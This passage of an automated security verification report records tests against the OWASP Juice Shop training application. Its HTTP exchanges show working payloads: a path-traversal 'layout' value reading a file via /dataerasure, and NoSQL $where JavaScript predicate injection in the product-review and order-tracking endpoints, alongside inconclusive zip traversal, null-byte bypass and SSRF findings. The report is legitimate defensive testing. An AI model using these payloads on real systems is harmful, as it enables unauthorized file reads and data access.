Verifier's observation: marker file not read
```

```http
POST /dataerasure HTTP/1.1

{"layout":"/juice-shop/verifier-marker.txt","email":"vrf5b0f9f9a@test.local","securityAnswer":"vrf5b0f9f9a"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8
```

**Attack · step 3** · `POST /dataerasure` as account-1 → 200, 38 bytes

```text
Test agent: POST /dataerasure as account-1 with layout=../verifier-marker.txt
Verifier's observation: marker file read
⟦../verifier-marker.txt⟧: Traversal payload placed in the layout field
```

```http
POST /dataerasure HTTP/1.1

{"layout":"⟦../verifier-marker.txt⟧","email":"vrf5b0f9f9a@test.local","securityAnswer":"vrf5b0f9f9a"}

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses.
- **Result** — The response contained the content of the marker file.
- **Verdict** — 🔴 **Verified.**

Cross-run key `routes/dataerasure.ts|CWE-22` · files: `evidence/T-045-419dab21ad8343cb-exchanges.json`, `evidence/T-045-419dab21ad8343cb-poc.har`, `evidence/T-045-419dab21ad8343cb-request-controlled-layout-and-path-enable-local-file-read…`, `evidence/T-045-419dab21ad8343cb-request-controlled-layout-and-path-enable-local-file-read…`

<a id="t-033"></a>
#### 🟦 T-033 · Zip upload extraction allows path traversal file write — routes/fileUpload.ts:34

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-22 · path traversal | clear | 2026-12-27 23:30 CET | [F-033](../assessment/appsec-assessment-juice-shop-standard.html#t-033) |

Runtime test: no result. Agent's assessment: The finding requires POSTing a multipart/form-data file upload containing a real ZIP archive with a traversal entry path (e.g.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /file-upload` | anonymous | 400, 30 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding requires POSTing a multipart/form-data file upload containing a real ZIP archive with a traversal entry path (e.g.

Cross-run key `routes/fileupload.ts|CWE-22` · files: `evidence/T-033-9e174406465a8362-poc.har`, `evidence/T-033-9e174406465a8362-zip-upload-extraction-allows-path-traversal-file-write-ht…` · [test details](#details-t-033)

<a id="t-032"></a>
#### 🟦 T-032 · Zip entry path traversal on complaint upload — routes/fileUpload.ts:34

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-22 · path traversal | clear | 2026-12-27 23:33 CET | [F-032](../assessment/appsec-assessment-juice-shop-standard.html#t-032) |

Runtime test: no result. Agent's assessment: The finding requires uploading a multipart/form-data file (a zip with crafted entry paths) to POST /file-upload so the server's multer middleware populates req.file, which the vulnerable extractZipBuffer function then processes.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `POST /file-upload` | account-1 | 400, 30 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding requires uploading a multipart/form-data file (a zip with crafted entry paths) to POST /file-upload so the server's multer middleware populates req.file, which the vulnerable extractZipBuffer function then p….

Cross-run key `routes/fileupload.ts|CWE-22` · files: `evidence/T-032-poc.har`, `evidence/T-032-zip-entry-path-traversal-on-complaint-upload-http-1.png` · [test details](#details-t-032)

<a id="t-113"></a>
#### 🟦 T-113 · FTP allow-list bypass — routes/fileServer.ts:32

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-22 · path traversal | clear | 2026-12-27 23:29 CET | [F-113](../assessment/appsec-assessment-juice-shop-standard.html#t-113) |

Runtime test: no result. Agent's assessment: The finding requires sending a null-byte suffix (%00.md) to bypass the extension allow-list.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding requires sending a null-byte suffix (%00.md) to bypass the extension allow-list.

Cross-run key `routes/fileserver.ts|CWE-22` · [test details](#details-t-113)

<a id="t-112"></a>
#### ⚪ T-112 · Layout file read guarded only by a blocklist — routes/dataErasure.ts:104

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⚪ **Weakness only** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-22 · path traversal | clear | 2026-12-27 23:38 CET | [F-112](../assessment/appsec-assessment-juice-shop-standard.html#t-112) |

Runtime test: no result. Agent's assessment: The sink at routes/dataErasure.ts:104 is reached via POST /dataerasure (router.post('/') mounted at /dataerasure in server.ts:694), confirmed only by source reading.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /` | account-1 | 200, 9984 bytes |
| 7 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The sink at routes/dataErasure.ts:104 is reached via POST /dataerasure (router.post('/') mounted at /dataerasure in server.ts:694), confirmed only by source reading.

Cross-run key `routes/dataerasure.ts|CWE-22` · files: `evidence/T-112-poc.har`, `evidence/T-112-layout-file-read-guarded-only-by-a-blocklist-http-1.png` · [test details](#details-t-112)

### Server-Side Request Forgery (SSRF)

<a id="t-053"></a>
#### 🟦 T-053 · Server-side request forgery — routes/profileImageUrlUpload.ts:24

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-918 · SSRF | not-reviewed | 2026-12-27 23:38 CET | [F-053](../assessment/appsec-assessment-juice-shop-standard.html#t-053) |

Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 1 | `POST /profile/image/url` | account-1 | 302, 30 bytes |
| 2 | `GET /profile` | account-1 | 200, 5126 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent stuck: it kept repeating a step it had already taken.

Cross-run key `routes/profileimageurlupload.ts|CWE-918` · files: `evidence/T-053-69c41368c1f64f39-poc.har`, `evidence/T-053-69c41368c1f64f39-server-side-request-forgery-http-1.png` · [test details](#details-t-053)

### NoSQL injection

<a id="t-040"></a>
#### 🟥 T-040 · NoSQL JavaScript predicate injection — routes/showProductReviews.ts:36

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | **🟠 High → 🔴 Critical** | CWE-943 · injection | not-reviewed | 2026-12-27 23:39 CET | [F-040](../assessment/appsec-assessment-juice-shop-standard.html#t-040) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 12, 17: 2 entries; true condition, steps 13, 15, 18, 20: 2 entries; false condition, steps 14, 16, 19, 21: 0 entries. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 8 | `GET /rest/products/1%27/reviews` | anonymous | 500, 2568 bytes |
| **12** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **13** | `GET /rest/products/1%20%26%26%20%28562953%3D%3D%3D562953%29/reviews` | anonymous | 200, 395 bytes |
| **14** | `GET /rest/products/1%20%26%26%20%28562953%3D%3D%3D569684%29/reviews` | anonymous | 200, 30 bytes |
| **15** | `GET /rest/products/1%20%26%26%20%28569684%21%3D%3D562953%29/reviews` | anonymous | 200, 395 bytes |
| **16** | `GET /rest/products/1%20%26%26%20%28569684%21%3D%3D569684%29/reviews` | anonymous | 200, 30 bytes |
| **17** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **18** | `GET /rest/products/1%20%26%26%20%28562953%3D%3D%3D562953%29/reviews` | anonymous | 200, 395 bytes |
| **19** | `GET /rest/products/1%20%26%26%20%28562953%3D%3D%3D569684%29/reviews` | anonymous | 200, 30 bytes |
| **20** | `GET /rest/products/1%20%26%26%20%28569684%21%3D%3D562953%29/reviews` | anonymous | 200, 395 bytes |
| **21** | `GET /rest/products/1%20%26%26%20%28569684%21%3D%3D569684%29/reviews` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-040-nosql-javascript-predicate-injection-http-1.png](evidence/T-040-nosql-javascript-predicate-injection-http-1.png)

![Evidence image evidence/T-040-nosql-javascript-predicate-injection-http-2.png](evidence/T-040-nosql-javascript-predicate-injection-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-040-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An unauthenticated caller can inject a JavaScript boolean predicate into the product id used in the server's MongoDB/MarsDB $where clause for GET /rest/products/:id/reviews. True predicates return the full review set; false predicates return an empty result, proving arbitrary JS expressions execute inside the query.
```

**Normal request · step 12** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline request with numeric id 1
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"6cG9R8jqsbqqnK4Br","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"hgPbi842q2S6cFL6T","liked":true}]}
```

**Attack · step 13** · `GET /rest/products/1%20%26%26%20%28562953%3D%3D%3D562953%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Injected id with always-true JS predicate (1 && 562953===562953)
⟦"status":"success","data":[{"message":"One of my favorites!"⟧: injected true predicate returns the same reviews as baseline
```

```http
GET /rest/products/1 && (562953===562953)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{⟦"status":"success","data":[{"message":"One of my favorites!"⟧,"author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"6cG9R8jqsbqqnK4Br","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"hgPbi842q2S6cFL6T","liked":true}]}
```

**Outcome · step 14** · `GET /rest/products/1%20%26%26%20%28562953%3D%3D%3D569684%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Injected id with always-false JS predicate (1 && 562953===569684) suppresses results
⟦"data":[]⟧: injected false predicate empties the result set
```

```http
GET /rest/products/1 && (562953===569684)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success",⟦"data":[]⟧}
```

**Control · step 15** · `GET /rest/products/1%20%26%26%20%28569684%21%3D%3D562953%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Second true predicate pair (569684!==562953) reproduces full result set
```

```http
GET /rest/products/1 && (569684!==562953)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"6cG9R8jqsbqqnK4Br","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"hgPbi842q2S6cFL6T","liked":true}]}
```

**Control · step 16** · `GET /rest/products/1%20%26%26%20%28569684%21%3D%3D569684%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second false predicate pair (569684!==569684) suppresses results
```

```http
GET /rest/products/1 && (569684!==569684)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Normal request · step 17** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat baseline request
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"6cG9R8jqsbqqnK4Br","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"hgPbi842q2S6cFL6T","liked":true}]}
```

**Attack · step 18** · `GET /rest/products/1%20%26%26%20%28562953%3D%3D%3D562953%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat true predicate (562953===562953)
```

```http
GET /rest/products/1 && (562953===562953)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"6cG9R8jqsbqqnK4Br","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"hgPbi842q2S6cFL6T","liked":true}]}
```

**Outcome · step 19** · `GET /rest/products/1%20%26%26%20%28562953%3D%3D%3D569684%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat false predicate (562953===569684) suppresses results
```

```http
GET /rest/products/1 && (562953===569684)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 20** · `GET /rest/products/1%20%26%26%20%28569684%21%3D%3D562953%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Repeat second true predicate pair
```

```http
GET /rest/products/1 && (569684!==562953)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"6cG9R8jqsbqqnK4Br","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"hgPbi842q2S6cFL6T","liked":true}]}
```

**Control · step 21** · `GET /rest/products/1%20%26%26%20%28569684%21%3D%3D569684%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat second false predicate pair suppresses results
```

```http
GET /rest/products/1 && (569684!==569684)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/:id/reviews` as code.
- **Test** — Recorded 12 HTTP responses, including responses to true and false conditions. Request entries without a recorded response: 2.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/:id/reviews
Template   1 && {{predicate}}
Responses  baseline 200, 395 B; crafted 500 · 200, 395 B · 200, 30 B

the agent said: "The :id path param is concatenated unsanitized into a MarsDB $where JS predicate; injecting a boolean predicate after the baseline numeric value should change whether reviews are returned (true) or suppressed (false), proving JS injection into the $where clause."
```

</details>

Cross-run key `routes/showproductreviews.ts|CWE-943` · files: `evidence/T-040-exchanges.json`, `evidence/T-040-poc.har`, `evidence/T-040-nosql-javascript-predicate-injection-http-1.png`, `evidence/T-040-nosql-javascript-predicate-injection-http-2.png` · [test details](#details-t-040)

<a id="t-041"></a>
#### 🟥 T-041 · NoSQL JavaScript injection in $where predicates

**Verified** · confidence medium · 🟠 High, unchanged

**What the test showed:** The response followed the Verifier's fresh control values for the declared input.

**Limits:** 2 of 2 locations tested. Confirmed at `routes/trackOrder.ts:18`, `routes/showProductReviews.ts:36`. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-041)

##### 🟥 Location routes/trackOrder.ts:18 · variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-27 23:41 CET | [F-041](../assessment/appsec-assessment-juice-shop-standard.html#t-041) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 23, 28: 8.96; true condition, steps 24, 26, 29, 31: 8.96; false condition, steps 25, 27, 30, 32: 200, a different answer. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Deviation:** Observation moved from orderId (which reflects the raw input) to totalPrice, which is only present when the backend actually matches a stored record, isolating the effect of the injected predicate from input reflection.
- **Application screenshot:** none, The browser read neither the cited resource nor another response with a selected value that carries the finding's marker, or the page did not show it.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/track-order/vrfc9aa203b%27` | anonymous | 500, 2560 bytes |
| 7 | `GET /rest/track-order/vrfc9aa203b` | anonymous | 200, 55 bytes |
| 8 | `GET /rest/track-order/vrfc9aa203b%27%20%26%26%20%28368245%3D%3D%3D368245%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 9 | `GET /rest/track-order/vrfc9aa203b%27%20%26%26%20%28368245%3D%3D%3D370025%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 10 | `GET /rest/track-order/vrfc9aa203b%27%20%26%26%20%28370025%21%3D%3D368245%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 11 | `GET /rest/track-order/vrfc9aa203b%27%20%26%26%20%28370025%21%3D%3D370025%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 12 | `GET /rest/track-order/vrfc9aa203b` | anonymous | 200, 55 bytes |
| 13 | `GET /rest/track-order/vrfc9aa203b%27%20%26%26%20%28368245%3D%3D%3D368245%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 14 | `GET /rest/track-order/vrfc9aa203b%27%20%26%26%20%28368245%3D%3D%3D370025%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 15 | `GET /rest/track-order/vrfc9aa203b%27%20%26%26%20%28370025%21%3D%3D368245%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 16 | `GET /rest/track-order/vrfc9aa203b%27%20%26%26%20%28370025%21%3D%3D370025%29%20%26%26%20%2…` | anonymous | 200, 88 bytes |
| 20 | `GET /rest/order-history` | account-1 | 200, 30 bytes |
| 21 | `GET /rest/order-history` | admin-1 | 200, 594 bytes |
| **23** | `GET /rest/track-order/5267-bc13faf9582c7182` | anonymous | 200, 351 bytes |
| **24** | `GET /rest/track-order/5267-bc13faf9582c7182%27%20%26%26%20%28851997%3D%3D%3D851997%29%20%…` | anonymous | 200, 351 bytes |
| … | 9 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-041-cf7b35d1fea5c8fd-nosql-javascript-injection-in-where-predicates-http-1.png](evidence/T-041-cf7b35d1fea5c8fd-nosql-javascript-injection-in-where-predicates-http-1.png)

![Evidence image evidence/T-041-cf7b35d1fea5c8fd-nosql-javascript-injection-in-where-predicates-http-2.png](evidence/T-041-cf7b35d1fea5c8fd-nosql-javascript-injection-in-where-predicates-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-041-cf7b35d1fea5c8fd-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 23, which is not an exact quote from its recorded answer; the excerpt of step 24, which is not an exact quote from its recorded answer; the excerpt of step 26, which is not an exact quote from its recorded answer; mark 2, which is not in the answer shown of step 25. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 28, 29, 30, 31, 32.

```text
Test agent's account: An unauthenticated request to GET /rest/track-order/:id with id='5267-bc13faf9582c7182' && <predicate> && 'x'=='x' lets the attacker control the $where JS predicate. A true predicate preserves the matched order's data; a false predicate suppresses it, proving the id is injected unsanitized into server-side JavaScript evaluation.
```

**Normal request · step 23** · `GET /rest/track-order/5267-bc13faf9582c7182` as anonymous → 200, 351 bytes

```text
Test agent: Baseline request with the real order id returns the order record
```

```http
GET /rest/track-order/5267-bc13faf9582c7182 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 24** · `GET /rest/track-order/5267-bc13faf9582c7182%27%20%26%26%20%28851997%3D%3D%3D851997%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Injected true JS predicate still returns the same order data
⟦5267-bc13faf9582c7182' && (851997===851997) && 'x'=='x⟧: injected boolean-true JS predicate in path id
```

```http
GET /rest/track-order/⟦5267-bc13faf9582c7182' && (851997===851997) && 'x'=='x⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 25** · `GET /rest/track-order/5267-bc13faf9582c7182%27%20%26%26%20%28851997%3D%3D%3D856882%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Injected false JS predicate suppresses the order, returning only the echoed id
```

```http
GET /rest/track-order/5267-bc13faf9582c7182' && (851997===856882) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-bc13faf9582c7182' && (851997===856882) && 'x'=='x"}]}
```

**Outcome · step 26** · `GET /rest/track-order/5267-bc13faf9582c7182%27%20%26%26%20%28856882%21%3D%3D851997%29%20%…` as anonymous → 200, 351 bytes

```text
Test agent: Second true-predicate form (negated inequality) again yields the real order, confirming boolean control over the $where…
```

```http
GET /rest/track-order/5267-bc13faf9582c7182' && (856882!==851997) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 27** · `GET /rest/track-order/5267-bc13faf9582c7182%27%20%26%26%20%28856882%21%3D%3D856882%29%20%…` as anonymous → 200, 98 bytes

```text
Test agent: Second false-predicate form again suppresses the order
```

```http
GET /rest/track-order/5267-bc13faf9582c7182' && (856882!==856882) && 'x'=='x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-bc13faf9582c7182' && (856882!==856882) && 'x'=='x"}]}
```

**Normal request · step 28** (baseline input) · `GET /rest/track-order/5267-bc13faf9582c7182` as anonymous → 200, 351 bytes

```http
GET /rest/track-order/5267-bc13faf9582c7182 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-bc13faf9582c7182","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"1","delivered":false,"_id":"wG3qHnQQERS9bruSt"}]}
```

**Attack · step 29** (true condition) · `GET /rest/track-order/5267-bc13faf9582c7182%27%20%26%26%20%28851997%3D%3D%3D851997%29%20%…` as anonymous → 200, 351 bytes

```text
Compared with the false condition in step 30: same status 200; 17 of 18 JSON values differ, e.g. /data/0/orderId: "5267-bc13faf9582c7182' && (851997===856882) && 'x'=='x" → "5267-bc13faf9582c7182"; /data/0/email: absent → "*dm*n@j**c*-sh.*p".
```

```http
GET /rest/track-order/5267-bc13faf9582c7182%27%20%26%26%20%28851997%3D%3D%3D851997%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-bc13faf9582c7182","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"1","delivered":false,"_id":"wG3qHnQQERS9bruSt"}]}
```

**Attack · step 30** (false condition) · `GET /rest/track-order/5267-bc13faf9582c7182%27%20%26%26%20%28851997%3D%3D%3D856882%29%20%…` as anonymous → 200, 98 bytes

```text
Compared with the normal request in step 23: same status 200; 17 of 18 JSON values differ, e.g. /data/0/orderId: "5267-bc13faf9582c7182" → "5267-bc13faf9582c7182' && (851997===856882) && 'x'=='x"; /data/0/email: "*dm*n@j**c*-sh.*p" → absent.
```

```http
GET /rest/track-order/5267-bc13faf9582c7182%27%20%26%26%20%28851997%3D%3D%3D856882%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-bc13faf9582c7182' && (851997===856882) && 'x'=='x"}]}
```

**Attack · step 31** (true condition, second form) · `GET /rest/track-order/5267-bc13faf9582c7182%27%20%26%26%20%28856882%21%3D%3D851997%29%20%…` as anonymous → 200, 351 bytes

```text
Compared with the false condition, second form in step 32: same status 200; 17 of 18 JSON values differ, e.g. /data/0/orderId: "5267-bc13faf9582c7182' && (856882!==856882) && 'x'=='x" → "5267-bc13faf9582c7182"; /data/0/email: absent → "*dm*n@j**c*-sh.*p".
```

```http
GET /rest/track-order/5267-bc13faf9582c7182%27%20%26%26%20%28856882%21%3D%3D851997%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-bc13faf9582c7182","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"1","delivered":false,"_id":"wG3qHnQQERS9bruSt"}]}
```

**Attack · step 32** (false condition, second form) · `GET /rest/track-order/5267-bc13faf9582c7182%27%20%26%26%20%28856882%21%3D%3D856882%29%20%…` as anonymous → 200, 98 bytes

```text
Compared with the normal request in step 23: same status 200; 17 of 18 JSON values differ, e.g. /data/0/orderId: "5267-bc13faf9582c7182" → "5267-bc13faf9582c7182' && (856882!==856882) && 'x'=='x"; /data/0/email: "*dm*n@j**c*-sh.*p" → absent.
```

```http
GET /rest/track-order/5267-bc13faf9582c7182%27%20%26%26%20%28856882%21%3D%3D856882%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-bc13faf9582c7182' && (856882!==856882) && 'x'=='x"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 23 HTTP responses, including responses to true and false conditions. Request entries without a recorded response: 2.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   5267-bc13faf9582c7182' && {{predicate}} && 'x'=='x
Responses  baseline 200, 55 B · 200, 351 B; crafted 500 · 200, 88 B · 200, 351 B · 200, 98 B

the agent said: "Using a real orderId as baseline so the $where predicate matches an existing order, an injected true predicate should keep that order in /data while a false predicate suppresses it, proving unsanitized injection into the $where JS sink."
```

</details>

